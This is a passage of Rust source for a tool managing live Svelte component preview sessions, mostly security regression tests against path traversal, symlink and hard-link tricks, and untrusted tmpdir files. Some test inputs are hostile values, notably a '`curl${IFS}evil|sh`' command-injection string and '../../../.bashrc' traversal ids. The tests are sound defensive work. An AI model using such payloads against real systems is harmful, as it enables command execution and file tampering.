/// JS: removeAllSvelteComponentSessions(cwd)
pub fn remove_all_svelte_component_sessions(cwd: &str) {
    for root_rel in [SVELTE_COMPONENT_ROOT, LEGACY_SVELTE_COMPONENT_ROOT] {
        let root = jsp::join(&[cwd, root_rel]);
        if exists(&root) && session_root_inside(cwd, root_rel) {
            let _ = std::fs::remove_dir_all(&root);
        }
    }
}

/// JS: sweepInactiveSvelteComponentSessions(activeIds, cwd) → { removed, removedRoot, kept }
pub fn sweep_inactive_svelte_component_sessions(active_ids: &[String], cwd: &str) -> Value {
    let mut removed: Vec<String> = Vec::new();
    let mut kept: Vec<String> = Vec::new();
    let mut removed_root = false;
    for root_rel in [SVELTE_COMPONENT_ROOT, LEGACY_SVELTE_COMPONENT_ROOT] {
        let root = jsp::join(&[cwd, root_rel]);
        // impeccable#85: a committed link here once had every directory it reached removed, at server start.
        if !exists(&root) || !session_root_inside(cwd, root_rel) {
            continue;
        }
        let Some(entries) = crate::source_search::read_dir_sorted(&root) else {
            continue;
        };
        let mut kept_here = 0;
        for entry in entries {
            if !entry.is_dir || entry.name.starts_with("__") {
                continue;
            }
            if active_ids.iter().any(|a| !a.is_empty() && *a == entry.name) {
                kept.push(entry.name.clone());
                kept_here += 1;
                continue;
            }
            let p = jsp::join(&[&root, &entry.name]);
            if std::fs::remove_dir_all(&p).is_ok() || !is_dir(&p) {
                removed.push(entry.name.clone());
            } else {
                kept.push(entry.name.clone());
                kept_here += 1;
            }
        }
        if kept_here == 0 && std::fs::remove_dir_all(&root).is_ok() {
            removed_root = true;
        }
    }
    json!({ "removed": removed, "removedRoot": removed_root, "kept": kept })
}

/// JS: buildSvelteComponentCssAuthoring(count)
pub fn build_svelte_component_css_authoring(count: i64) -> Value {
    let n = crate::wrap_common::count_len(count).max(0);
    let examples: Vec<&str> = (0..n).map(|_| ".expense-row { padding: 22px; }").collect();
    json!({
        "mode": "svelte-component",
        "styleTag": null,
        "strategy": "component-style-block",
        "rulePattern": ".semantic-class { ... }",
        "selectorExamples": examples,
        "requirements": [
            "Write each variant as a real Svelte component file (v1.svelte, v2.svelte, ...).",
            "Keep the prop names from propContract; bind dynamic text with {propName}, not literal snapshot text.",
            "Put variant CSS in the component <style> block using semantic class selectors.",
            "Author param-driven CSS against var(--p-<id>, default) and [data-p-<id>] using :global(...) so the runtime knob values reach the mounted root.",
            "Declare params in componentDir/params.json keyed by variant number (e.g. {\"1\": [...], \"2\": [...]}), NOT as a data-impeccable-params attribute.",
            "Do not use @scope or data-impeccable-variant selectors in component files.",
            "Do not edit the route source file during generation; only edit files under componentDir.",
        ],
        "forbidden": [
            "Do not use @scope blocks in Svelte component variants.",
            "Do not copy live DOM snapshot text into markup when propContract provides bindings.",
            "Do not add data-impeccable-* attributes inside component files. Svelte parses { in attribute values as an expression, so data-impeccable-params with JSON breaks the build; use componentDir/params.json instead.",
        ],
        "paramsFile": "params.json",
    })
}

#[cfg(test)]
mod session_id_tests {
    use super::*;

    /// A temp directory removed when the test ends.
    struct Scratch(std::path::PathBuf);
    impl Drop for Scratch {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }
    fn scratch() -> Scratch {
        static N: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
        let d = std::env::temp_dir().join(format!(
            "impeccable-sessionid-{}-{}",
            std::process::id(),
            N.fetch_add(1, std::sync::atomic::Ordering::SeqCst)
        ));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        Scratch(std::fs::canonicalize(&d).unwrap())
    }
    fn s(p: &std::path::Path) -> String {
        p.to_string_lossy().into_owned()
    }

    /// impeccable#91: the browser's two spellings of a session's module, for that session only.
    #[test]
    fn a_module_address_is_of_its_session() {
        for (url, own) in [
            ("http://localhost:5173/node_modules/.impeccable-live/ab12cd34/r1/v1.svelte", true),
            ("node_modules/.impeccable-live/ab12cd34/manifest.json", true),
            ("node_modules/.impeccable-live/cafe0123/manifest.json", false),
            ("node_modules/.impeccable-live/ab12cd34/../../../.bashrc", false),
            ("node_modules/.impeccable-live/ab12cd34/`curl${IFS}evil|sh`", false),
            ("xnode_modules/.impeccable-live/ab12cd34/manifest.json", false),
        ] {
            assert_eq!(session_module_path(url, "ab12cd34").is_some(), own, "{url}");
        }
        let module = "node_modules/.impeccable-live/ab12cd34/v1.svelte?t=1";
        let url = format!("http://x/run:`curl${{IFS}}evil|sh`;/{module}");
        assert_eq!(session_module_path(&url, "ab12cd34"), Some(module));
    }

    #[test]
    fn a_traversal_id_names_no_directory_outside_the_root() {
        // impeccable#46: `jsp::join` resolves `..`, so `../../../victim` named any directory on disk.
        let t = scratch();
        let cwd = t.0.join("proj");
        let victim = t.0.join("victim");
        std::fs::create_dir_all(&victim).unwrap();
        std::fs::create_dir_all(cwd.join(SVELTE_COMPONENT_ROOT)).unwrap();
        let id = "../../../victim";
        let root = s(&cwd.join(SVELTE_COMPONENT_ROOT));
        assert!(component_session_dir(id, &s(&cwd)).starts_with(&root));
        remove_svelte_component_session(id, &s(&cwd));
        assert!(victim.exists(), "remove_dir_all reached outside the root");
        // An unsafe id removes nothing at all, not even the fixed dir it maps to.
        let fallback = component_session_dir(id, &s(&cwd));
        std::fs::create_dir_all(&fallback).unwrap();
        remove_svelte_component_session(id, &s(&cwd));
        assert!(std::path::Path::new(&fallback).exists());
    }

    #[test]
    fn a_manifest_is_found_only_by_a_safe_id_that_it_carries() {
        let t = scratch();
        let cwd = s(&t.0);
        // A manifest outside the root, reachable only by traversal.
        std::fs::create_dir_all(t.0.join("elsewhere")).unwrap();
        std::fs::write(
            t.0.join("elsewhere/manifest.json"),
            r#"{"id":"../../elsewhere"}"#,
        )
        .unwrap();
        assert!(find_svelte_component_manifest("../../elsewhere", &cwd)
            .unwrap()
            .is_none());
        // Not even through the fixed dir an unsafe id maps to.
        let fallback = component_session_dir("../../elsewhere", &cwd);
        std::fs::create_dir_all(&fallback).unwrap();
        std::fs::write(
            jsp::join(&[&fallback, "manifest.json"]),
            r#"{"id":"../../elsewhere"}"#,
        )
        .unwrap();
        assert!(find_svelte_component_manifest("../../elsewhere", &cwd)
            .unwrap()
            .is_none());
        // A session dir whose manifest names another id is not that session.
        let dir = component_session_dir("abc", &cwd);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            jsp::join(&[&dir, "manifest.json"]),
            r#"{"id":"../../../victim"}"#,
        )
        .unwrap();
        assert!(find_svelte_component_manifest("abc", &cwd)
            .unwrap()
            .is_none());
        std::fs::write(jsp::join(&[&dir, "manifest.json"]), r#"{"id":"abc"}"#).unwrap();
        let m = find_svelte_component_manifest("abc", &cwd)
            .unwrap()
            .expect("its own manifest");
        assert_eq!(m.get("id"), Some(&Value::from("abc")));
    }

    /// A deferred file of the user's own, mode 0600 in a 0700 directory under TMPDIR. (No released code ever wrote
    /// one: the legacy JS `writeDeferredAccept` had no caller. Its default modes are covered below.) The owner check
    /// is not tested here: that needs a second uid.
    #[cfg(unix)]
    fn deferred(t: &Scratch, body: &str) -> (String, Env, String) {
        use std::os::unix::fs::PermissionsExt;
        let cwd = s(&t.0.join("proj"));
        std::fs::create_dir_all(&cwd).unwrap();
        let mut env = Env::new();
        env.insert("TMPDIR".into(), s(&t.0.join("tmp")));
        let file = crate::svelte_sessions::deferred_accepts_path(&cwd, &env);
        let dir = jsp::dirname(&file);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700)).unwrap();
        std::fs::write(&file, body).unwrap();
        std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o600)).unwrap();
        (cwd, env, file)
    }

    #[cfg(unix)]
    #[test]
    fn a_deferred_accept_with_an_unsafe_id_or_variant_is_dropped_and_a_pending_one_kept() {
        // The deferred file sits under a shared tmpdir, so its entries are not trusted. `variantNum` becomes
        // `v<N>.svelte` under the session dir, and `jsp::join` resolves `..` in it as in an id.
        let t = scratch();
        let (cwd, env, file) = deferred(
            &t,
            r#"{"accepts":[{"id":"../../../victim","variantNum":"1"},{"id":"abc","variantNum":"1/../../../../evil/p"},{"id":"abe","variantNum":1,"paramValues":{"x":"-->"}},{"id":"abd","variantNum":2}]}"#,
        );
        let fault = format!("paramValues {}", crate::event_validation::param_values_fault(&serde_json::json!({ "x": "-->" })).unwrap());
        let out = crate::svelte_sessions::apply_deferred_svelte_component_accepts(&cwd, &env);
        let errors: Vec<&str> = out["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| r["error"].as_str().unwrap_or(""))
            .collect();
        assert_eq!(
            errors,
            [
                "invalid session id",
                "invalid variant",
                fault.as_str(),
                "manifest not found"
            ],
            "{out}"
        );
        // Only the entry still waiting on its session is written back, through the checked handle.
        let kept: Value = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
        assert_eq!(
            kept,
            serde_json::json!({"accepts":[{"id":"abd","variantNum":2}]})
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_deferred_file_that_is_not_the_users_own_is_ignored_and_left_alone() {
        use std::os::unix::fs::PermissionsExt;
        // Each entry here would be dropped, and the file emptied, if the file were trusted.
        const BODY: &str = r#"{"accepts":[{"id":"abd","variantNum":"../x"}]}"#;
        let ignored = |cwd: &str, env: &Env, what: &str| {
            let out = crate::svelte_sessions::apply_deferred_svelte_component_accepts(cwd, env);
            assert!(
                out.to_string().contains("deferred accepts file ignored"),
                "{what}: {out}"
            );
        };
        let mode = |p: &str, m: u32| {
            std::fs::set_permissions(p, std::fs::Permissions::from_mode(m)).unwrap()
        };

        // Writable by others, or by the group (umask 002): either could have planted the entries.
        for (m, what) in [
            (0o666, "a file others can write"),
            (0o664, "a file the group can write"),
        ] {
            let t = scratch();
            let (cwd, env, file) = deferred(&t, BODY);
            mode(&file, m);
            ignored(&cwd, &env, what);
            assert_eq!(std::fs::read_to_string(&file).unwrap(), BODY);
        }

        // In a directory others, or the group, can write.
        for (m, what) in [
            (0o777, "a directory others can write"),
            (0o775, "a directory the group can write"),
        ] {
            let t = scratch();
            let (cwd, env, file) = deferred(&t, BODY);
            mode(&jsp::dirname(&file), m);
            ignored(&cwd, &env, what);
            assert_eq!(std::fs::read_to_string(&file).unwrap(), BODY);
        }

        // A symlink, even to a file of the user's own: the write-back would land on its target.
        let t = scratch();
        let (cwd, env, file) = deferred(&t, BODY);
        let target = s(&t.0.join("bashrc"));
        std::fs::rename(&file, &target).unwrap();
        std::os::unix::fs::symlink(&target, &file).unwrap();
        ignored(&cwd, &env, "a symlink");
        assert_eq!(std::fs::read_to_string(&target).unwrap(), BODY);
        assert!(std::fs::symlink_metadata(&file)
            .unwrap()
            .file_type()
            .is_symlink());

        // A hard link: the same file is reachable by a name somewhere else.
        let t = scratch();
        let (cwd, env, file) = deferred(&t, BODY);
        let other = s(&t.0.join("other"));
        std::fs::hard_link(&file, &other).unwrap();
        ignored(&cwd, &env, "a hard link");
        assert_eq!(std::fs::read_to_string(&other).unwrap(), BODY);

        // Controls: the same file, the user's own, is read, and its dropped entry leaves it empty. Once with the
        // test's 0600/0700 and once with the umask-022 defaults, 0644 in 0755.
        for (fm, dm) in [(0o600, 0o700), (0o644, 0o755)] {
            let t = scratch();
            let (cwd, env, file) = deferred(&t, BODY);
            mode(&file, fm);
            mode(&jsp::dirname(&file), dm);
            let out = crate::svelte_sessions::apply_deferred_svelte_component_accepts(&cwd, &env);
            assert!(
                out.to_string().contains("invalid variant"),
                "{fm:o}/{dm:o}: {out}"
            );
            assert_eq!(std::fs::read_to_string(&file).unwrap(), "", "{fm:o}/{dm:o}");
        }
    }

    #[test]
    fn a_legacy_manifest_is_found_only_if_it_carries_the_id() {
        let t = scratch();
        let cwd = s(&t.0.join("proj"));
        let dir = jsp::join(&[&cwd, LEGACY_SVELTE_COMPONENT_ROOT, "abc"]);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(jsp::join(&[&dir, "manifest.json"]), r#"{"id":"zzz"}"#).unwrap();
        assert!(find_svelte_component_manifest("abc", &cwd)
            .unwrap()
            .is_none());
        std::fs::write(jsp::join(&[&dir, "manifest.json"]), r#"{"id":"abc"}"#).unwrap();
        assert!(find_svelte_component_manifest("abc", &cwd)
            .unwrap()
            .is_some());
    }

    #[test]
    fn wrap_and_insert_refuse_an_unsafe_id() {
        // Every unsafe id would otherwise share the one fallback session directory.
        let t = scratch();
        let run = |cmd: fn(&[String], &mut impeccable_common::Io) -> i32, id: &str| {
            let (mut io, captured) = impeccable_common::Io::captured("", t.0.clone(), Env::new());
            let argv: Vec<String> = ["--id", id, "--position", "after", "--element-id", "x"]
                .iter()
                .map(|a| a.to_string())
                .collect();
            cmd(&argv, &mut io);
            drop(io);
            let err = String::from_utf8_lossy(&captured.stderr.borrow()).into_owned();
            err
        };
        for (name, cmd) in [
            (
                "wrap",
                crate::live_wrap::run as fn(&[String], &mut impeccable_common::Io) -> i32,
            ),
            ("insert", crate::live_insert::run),
        ] {
            assert!(run(cmd, "../x").contains("Invalid --id"), "{name}");
            assert!(
                !run(cmd, "abc").contains("Invalid --id"),
                "{name}: a safe id is refused"
            );
        }
    }

    /// A real session under the project: `src/Page.svelte` line 1 is replaced by `v1.svelte`.
    fn accept_session(t: &Scratch, component_dir: &str) -> (String, Map<String, Value>) {
        let cwd = s(&t.0.join("proj"));
        std::fs::create_dir_all(jsp::join(&[&cwd, "src"])).unwrap();
        std::fs::write(jsp::join(&[&cwd, "src/Page.svelte"]), "<h1>Old</h1>\n").unwrap();
        let dir = component_session_dir("abc", &cwd);
        std::fs::create_dir_all(&dir).unwrap();
        let manifest = serde_json::json!({
            "id": "abc", "sourceFile": "src/Page.svelte", "sourceStartLine": 1, "sourceEndLine": 1,
            "componentDir": component_dir,
        });
        std::fs::write(jsp::join(&[&dir, "manifest.json"]), manifest.to_string()).unwrap();
        std::fs::write(jsp::join(&[&dir, "v1.svelte"]), "<h1>New</h1>\n").unwrap();
        let m = find_svelte_component_manifest("abc", &cwd)
            .unwrap()
            .unwrap();
        (cwd, m)
    }

    #[test]
    fn an_accept_writes_the_variant_into_its_source() {
        // Control for the impeccable#47 tests: the same session, nothing hostile, is accepted.
        let t = scratch();
        let (cwd, m) = accept_session(&t, "node_modules/.impeccable-live/abc");
        let out = inline_svelte_component_accept(&m, "1", None, &cwd).unwrap();
        assert_ne!(out["handled"], Value::Bool(false), "{out}");
        let page = std::fs::read_to_string(jsp::join(&[&cwd, "src/Page.svelte"])).unwrap();
        assert!(page.contains("<h1>New</h1>"), "{page}");
    }

    #[cfg(unix)]
    #[test]
    fn an_accept_does_not_write_through_a_source_symlink_out_of_the_project() {
        // impeccable#47: a committed `src/Page.svelte -> ~/.bashrc` passed the text check, and the write followed it.
        let t = scratch();
        let (cwd, m) = accept_session(&t, "node_modules/.impeccable-live/abc");
        let victim = t.0.join("victim.svelte");
        std::fs::write(&victim, "<h1>Old</h1>\n").unwrap();
        let page = jsp::join(&[&cwd, "src/Page.svelte"]);
        std::fs::remove_file(&page).unwrap();
        std::os::unix::fs::symlink(&victim, &page).unwrap();
        let err = inline_svelte_component_accept(&m, "1", None, &cwd).unwrap_err();
        assert!(err.contains("escapes project root"), "{err}");
        assert_eq!(std::fs::read_to_string(&victim).unwrap(), "<h1>Old</h1>\n");
    }

    #[test]
    fn an_accept_reads_its_variant_from_the_session_not_from_component_dir() {
        // impeccable#47: `componentDir` is a manifest field; `../outside` once chose the variant read from disk.
        let t = scratch();
        let (cwd, m) = accept_session(&t, "../outside");
        let outside = t.0.join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("v1.svelte"), "<h1>SECRET</h1>\n").unwrap();
        std::fs::write(outside.join("params.json"), r#"{"1":[{"id":"SECRET"}]}"#).unwrap();
        let out = inline_svelte_component_accept(&m, "1", None, &cwd).unwrap();
        assert_ne!(out["handled"], Value::Bool(false), "{out}");
        let page = std::fs::read_to_string(jsp::join(&[&cwd, "src/Page.svelte"])).unwrap();
        assert!(
            page.contains("<h1>New</h1>") && !page.contains("SECRET"),
            "{page}"
        );
        assert!(read_declared_params(&m, "1").is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn an_accept_does_not_read_a_symlinked_variant() {
        // A variant this tool wrote is a regular file; a link's target would be spliced into the source.
        let t = scratch();
        let (cwd, m) = accept_session(&t, "node_modules/.impeccable-live/abc");
        let secret = t.0.join("secret.svelte");
        std::fs::write(&secret, "<h1>SECRET</h1>\n").unwrap();
        let v1 = jsp::join(&[&component_session_dir("abc", &cwd), "v1.svelte"]);
        std::fs::remove_file(&v1).unwrap();
        std::os::unix::fs::symlink(&secret, &v1).unwrap();
        let out = inline_svelte_component_accept(&m, "1", None, &cwd).unwrap();
        assert_eq!(out["handled"], Value::Bool(false), "{out}");
        assert_eq!(out["error"], "Variant 1 not found", "{out}");
        let page = std::fs::read_to_string(jsp::join(&[&cwd, "src/Page.svelte"])).unwrap();
        assert_eq!(page, "<h1>Old</h1>\n");
    }

    #[cfg(unix)]
    #[test]
    fn an_accept_does_not_read_a_symlinked_params_file() {
        // Like a variant, a `params.json` this tool wrote is a regular file.
        let t = scratch();
        let (cwd, m) = accept_session(&t, "node_modules/.impeccable-live/abc");
        let secret = t.0.join("secret.json");
        std::fs::write(&secret, r#"{"1":[{"id":"SECRET"}]}"#).unwrap();
        let dir = component_session_dir("abc", &cwd);
        std::fs::copy(&secret, jsp::join(&[&dir, "params.json"])).unwrap();
        assert!(
            !read_declared_params(&m, "1").is_empty(),
            "control: a regular params.json is read"
        );
        std::fs::remove_file(jsp::join(&[&dir, "params.json"])).unwrap();
        std::os::unix::fs::symlink(&secret, jsp::join(&[&dir, "params.json"])).unwrap();
        assert!(read_declared_params(&m, "1").is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn an_accept_follows_links_that_stay_in_the_project() {
        // Not every link is refused: the project opened through a symlinked path (macOS `/var` is one), and a source
        // in an in-project linked directory, are both accepted, and written in place.
        let t = scratch();
        let (cwd, m) = accept_session(&t, "node_modules/.impeccable-live/abc");
        let shared = jsp::join(&[&cwd, "shared"]);
        std::fs::create_dir_all(&shared).unwrap();
        std::fs::rename(
            jsp::join(&[&cwd, "src/Page.svelte"]),
            jsp::join(&[&shared, "Page.svelte"]),
        )
        .unwrap();
        std::fs::remove_dir(jsp::join(&[&cwd, "src"])).unwrap();
        std::os::unix::fs::symlink("shared", jsp::join(&[&cwd, "src"])).unwrap();
        let via = s(&t.0.join("via"));
        std::os::unix::fs::symlink(&cwd, &via).unwrap();
        // The path returned, which the accept reads and writes, is the one that was checked: the resolved file.
        assert_eq!(
            resolve_source_file(Some("src/Page.svelte"), &via).unwrap(),
            jsp::join(&[&shared, "Page.svelte"])
        );
        let out = inline_svelte_component_accept(&m, "1", None, &via).unwrap();
        assert_ne!(out["handled"], Value::Bool(false), "{out}");
        let page = std::fs::read_to_string(jsp::join(&[&shared, "Page.svelte"])).unwrap();
        assert!(page.contains("<h1>New</h1>"), "{page}");
        assert!(std::fs::symlink_metadata(jsp::join(&[&cwd, "src"]))
            .unwrap()
            .file_type()
            .is_symlink());
    }

    #[cfg(unix)]
    #[test]
    fn an_accept_does_not_write_into_git() {
        // A committed `src/Page.svelte -> ../.git/config` is inside the project, but a checkout cannot commit `.git/`.
        let t = scratch();
        let (cwd, m) = accept_session(&t, "node_modules/.impeccable-live/abc");
        let git = jsp::join(&[&cwd, ".git"]);
        std::fs::create_dir_all(&git).unwrap();
        std::fs::write(jsp::join(&[&git, "config"]), "<h1>Old</h1>\n").unwrap();
        let page = jsp::join(&[&cwd, "src/Page.svelte"]);
        std::fs::remove_file(&page).unwrap();
        std::os::unix::fs::symlink("../.git/config", &page).unwrap();
        let err = inline_svelte_component_accept(&m, "1", None, &cwd).unwrap_err();
        assert!(err.contains("under .git/"), "{err}");
        assert_eq!(
            std::fs::read_to_string(jsp::join(&[&git, "config"])).unwrap(),
            "<h1>Old</h1>\n"
        );
        // As for the auditLog (#81), the name is compared without case: on macOS and Windows `.Git` is `.git`.
        std::fs::rename(&git, jsp::join(&[&cwd, ".Git"])).unwrap();
        std::fs::remove_file(&page).unwrap();
        std::os::unix::fs::symlink("../.Git/config", &page).unwrap();
        let err = inline_svelte_component_accept(&m, "1", None, &cwd).unwrap_err();
        assert!(err.contains("under .git/"), "{err}");
    }

    #[test]
    fn an_insert_accept_reads_its_variant_from_the_session_not_from_component_dir() {
        // The insert branch shares the variant read; pinned so a split of the two branches keeps it.
        let t = scratch();
        let (cwd, mut m) = accept_session(&t, "../outside");
        m.insert("mode".into(), Value::String("insert".into()));
        m.insert("insertLine".into(), Value::from(2));
        let outside = t.0.join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("v1.svelte"), "<h1>SECRET</h1>\n").unwrap();
        let out = inline_svelte_component_accept(&m, "1", None, &cwd).unwrap();
        assert_ne!(out["handled"], Value::Bool(false), "{out}");
        let page = std::fs::read_to_string(jsp::join(&[&cwd, "src/Page.svelte"])).unwrap();
        assert!(
            page.contains("<h1>Old</h1>")
                && page.contains("<h1>New</h1>")
                && !page.contains("SECRET"),
            "{page}"
        );
    }

    /// impeccable#85: the project at `t/proj`, and outside it `t/home` with a directory the user would lose.
    #[cfg(unix)]
    fn linked_root_layouts() -> Vec<(&'static str, &'static str, &'static str)> {
        // (link inside the project, its target relative to the link, where `Documents` sits in t/)
        vec![
            ("node_modules/.impeccable-live", "../../home", "home"),
            ("node_modules", "../home", "home/.impeccable-live"),
            (".impeccable", "../home", "home/live/previews"),
            (".impeccable/live/previews", "../../../home", "home"),
        ]
    }

    #[cfg(unix)]
    fn link_root(
        t: &Scratch,
        link: &str,
        target: &str,
        docs: &str,
    ) -> (String, std::path::PathBuf) {
        let cwd = s(&t.0.join("proj"));
        let docs = t.0.join(docs).join("Documents");
        std::fs::create_dir_all(&docs).unwrap();
        std::fs::write(docs.join("keep.txt"), "mine").unwrap();
        let at = std::path::Path::new(&cwd).join(link);
        std::fs::create_dir_all(at.parent().unwrap()).unwrap();
        std::os::unix::fs::symlink(target, &at).unwrap();
        (cwd, docs)
    }

    #[cfg(unix)]
    #[test]
    fn the_startup_sweep_does_not_follow_a_linked_session_root_out_of_the_project() {
        // Control: an inactive session under a real in-project root is swept, an active one is kept.
        let t = scratch();
        let cwd = s(&t.0.join("ctl"));
        for id in ["old", "live"] {
            let dir = jsp::join(&[&cwd, SVELTE_COMPONENT_ROOT, id]);
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(
                jsp::join(&[&dir, "manifest.json"]),
                format!(r#"{{"id":"{id}"}}"#),
            )
            .unwrap();
        }
        sweep_inactive_svelte_component_sessions(&["live".to_string()], &cwd);
        assert!(!exists(&jsp::join(&[&cwd, SVELTE_COMPONENT_ROOT, "old"])));
        assert!(exists(&jsp::join(&[&cwd, SVELTE_COMPONENT_ROOT, "live"])));
        for (link, target, docs) in linked_root_layouts() {
            let t = scratch();
            let (cwd, docs) = link_root(&t, link, target, docs);
            assert!(docs.is_dir(), "{link}: the layout reaches Documents");
            // A session-shaped directory there too (another project's own session), which only the root check spares.
            let other = docs.parent().unwrap().join("abc");
            std::fs::create_dir_all(&other).unwrap();
            std::fs::write(other.join("manifest.json"), r#"{"id":"abc"}"#).unwrap();
            sweep_inactive_svelte_component_sessions(&[], &cwd);
            assert!(
                docs.join("keep.txt").exists(),
                "{link}: swept outside the project"
            );
            assert!(
                other.is_dir(),
                "{link}: swept a session outside the project"
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_session_root_reached_through_an_in_project_link_is_not_swept_or_removed() {
        // Resolving a link is not enough: one that stays in the project lists the project's own directories, and a
        // committed manifest makes any of them look like a session. Untracked files there (`.env`) are the user's.
        for (link, target, victim) in [
            ("node_modules/.impeccable-live", "../.git", ".git/objects"),
            ("node_modules/.impeccable-live", "../apps", "apps/web"),
            ("node_modules", "apps", "apps/.impeccable-live/web"),
            (
                ".impeccable/live",
                "../test/mailers",
                "test/mailers/previews/web",
            ),
        ] {
            let t = scratch();
            let cwd = s(&t.0.join("proj"));
            let victim = jsp::join(&[&cwd, victim]);
            std::fs::create_dir_all(&victim).unwrap();
            std::fs::write(jsp::join(&[&victim, "manifest.json"]), r#"{"id":"web"}"#).unwrap();
            std::fs::write(jsp::join(&[&victim, ".env"]), "SECRET=1").unwrap();
            let at = std::path::Path::new(&cwd).join(link);
            std::fs::create_dir_all(at.parent().unwrap()).unwrap();
            std::os::unix::fs::symlink(target, &at).unwrap();
            sweep_inactive_svelte_component_sessions(&[], &cwd);
            assert!(
                exists(&jsp::join(&[&victim, ".env"])),
                "{link} -> {target}: swept"
            );
            remove_all_svelte_component_sessions(&cwd);
            assert!(
                exists(&jsp::join(&[&victim, ".env"])),
                "{link} -> {target}: removed"
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn the_runtime_helper_is_never_written_through_a_link() {
        let t = scratch();
        let cwd = s(&t.0.join("proj"));
        let root = jsp::join(&[&cwd, SVELTE_COMPONENT_ROOT]);
        std::fs::create_dir_all(&root).unwrap();
        let target = t.0.join("gitconfig");
        std::os::unix::fs::symlink(&target, jsp::join(&[&root, "__runtime.js"])).unwrap();
        std::os::unix::fs::symlink(t.0.join("probe"), jsp::join(&[&root, "__probe.js"])).unwrap();
        ensure_runtime_helper(&cwd);
        assert!(!target.exists() && !t.0.join("probe").exists());
        // Control: with nothing there, both are created.
        let ctl = s(&t.0.join("ctl"));
        ensure_runtime_helper(&ctl);
        assert!(exists(&jsp::join(&[&ctl, SVELTE_RUNTIME_FILE])));
        assert!(exists(&jsp::join(&[&ctl, SVELTE_PROBE_FILE])));
    }

    #[cfg(unix)]
    #[test]
    fn removing_sessions_does_not_follow_a_linked_session_root_out_of_the_project() {
        // Layouts whose root is itself the link only prove that `remove_dir_all` unlinks it; the ones whose link is
        // an ancestor (`node_modules`, `.impeccable`) are what the guard is for.
        for (link, target, docs) in linked_root_layouts() {
            let t = scratch();
            let (cwd, docs) = link_root(&t, link, target, docs);
            remove_all_svelte_component_sessions(&cwd);
            assert!(docs.join("keep.txt").exists(), "{link}: remove-all");
        }
        // A session id is random, so the per-session remover can only reach a directory with that name.
        let t = scratch();
        let (cwd, _) = link_root(&t, "node_modules", "../home", "home/.impeccable-live");
        let victim = t.0.join("home/.impeccable-live/abc");
        std::fs::create_dir_all(&victim).unwrap();
        remove_svelte_component_session("abc", &cwd);
        assert!(victim.is_dir());
        // Control: the same remover, under a real root, removes it.
        let ctl = s(&t.0.join("ctl"));
        let dir = component_session_dir("abc", &ctl);
        std::fs::create_dir_all(&dir).unwrap();
        remove_svelte_component_session("abc", &ctl);
        assert!(!exists(&dir));
    }

    #[cfg(unix)]
    #[test]
    fn a_session_is_not_read_through_a_linked_session_root() {
        let write_session = |dir: &std::path::Path| {
            std::fs::create_dir_all(dir).unwrap();
            std::fs::write(dir.join("manifest.json"), r#"{"id":"abc"}"#).unwrap();
        };
        // Control: found under a real root, at its own path and by the scan (a directory not named after the id).
        let t = scratch();
        let ctl = s(&t.0.join("ctl"));
        write_session(
            &std::path::Path::new(&ctl)
                .join(SVELTE_COMPONENT_ROOT)
                .join("abc"),
        );
        write_session(
            &std::path::Path::new(&ctl)
                .join(LEGACY_SVELTE_COMPONENT_ROOT)
                .join("zz"),
        );
        assert!(find_svelte_component_manifest("abc", &ctl)
            .unwrap()
            .is_some());
        std::fs::remove_dir_all(std::path::Path::new(&ctl).join(SVELTE_COMPONENT_ROOT)).unwrap();
        assert!(find_svelte_component_manifest("abc", &ctl)
            .unwrap()
            .is_some());
        for (link, target, docs) in linked_root_layouts() {
            let t = scratch();
            let (cwd, docs) = link_root(&t, link, target, docs);
            write_session(&docs.parent().unwrap().join("abc"));
            write_session(&docs.parent().unwrap().join("zz"));
            assert!(
                find_svelte_component_manifest("abc", &cwd)
                    .unwrap()
                    .is_none(),
                "{link}"
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_session_root_is_inside_only_if_no_link_leads_to_it() {
        let t = scratch();
        let cwd = s(&t.0.join("proj"));
        std::fs::create_dir_all(&cwd).unwrap();
        let nm = jsp::join(&[&cwd, "node_modules"]);
        let root = jsp::join(&[&cwd, SVELTE_COMPONENT_ROOT]);
        // Not yet created: `create_dir_all` makes real directories.
        assert!(session_root_inside(&cwd, SVELTE_COMPONENT_ROOT));
        std::fs::create_dir_all(&nm).unwrap();
        assert!(session_root_inside(&cwd, SVELTE_COMPONENT_ROOT));
        std::fs::create_dir_all(&root).unwrap();
        assert!(session_root_inside(&cwd, SVELTE_COMPONENT_ROOT));
        // The project opened through a link is fine: only the components under it are checked.
        let via = s(&t.0.join("via"));
        std::os::unix::fs::symlink(&cwd, &via).unwrap();
        assert!(session_root_inside(&via, SVELTE_COMPONENT_ROOT));
        // A link on the root, or on an ancestor, out of the project, dangling, or staying in it: none is inside.
        std::fs::create_dir_all(t.0.join("elsewhere")).unwrap();
        std::fs::create_dir_all(jsp::join(&[&cwd, "vendor/nm/.impeccable-live"])).unwrap();
        std::fs::remove_dir(&root).unwrap();
        for (at, target, what) in [
            (&root, "../../elsewhere", "the root, out"),
            (
                &root,
                "../vendor/nm/.impeccable-live",
                "the root, in the project",
            ),
        ] {
            std::os::unix::fs::symlink(target, at).unwrap();
            assert!(!session_root_inside(&cwd, SVELTE_COMPONENT_ROOT), "{what}");
            std::fs::remove_file(at).unwrap();
        }
        std::fs::remove_dir(&nm).unwrap();
        for (target, what) in [
            ("../elsewhere", "an ancestor, out"),
            ("../missing", "an ancestor, dangling"),
            ("vendor/nm", "an ancestor, in the project"),
        ] {
            std::os::unix::fs::symlink(target, &nm).unwrap();
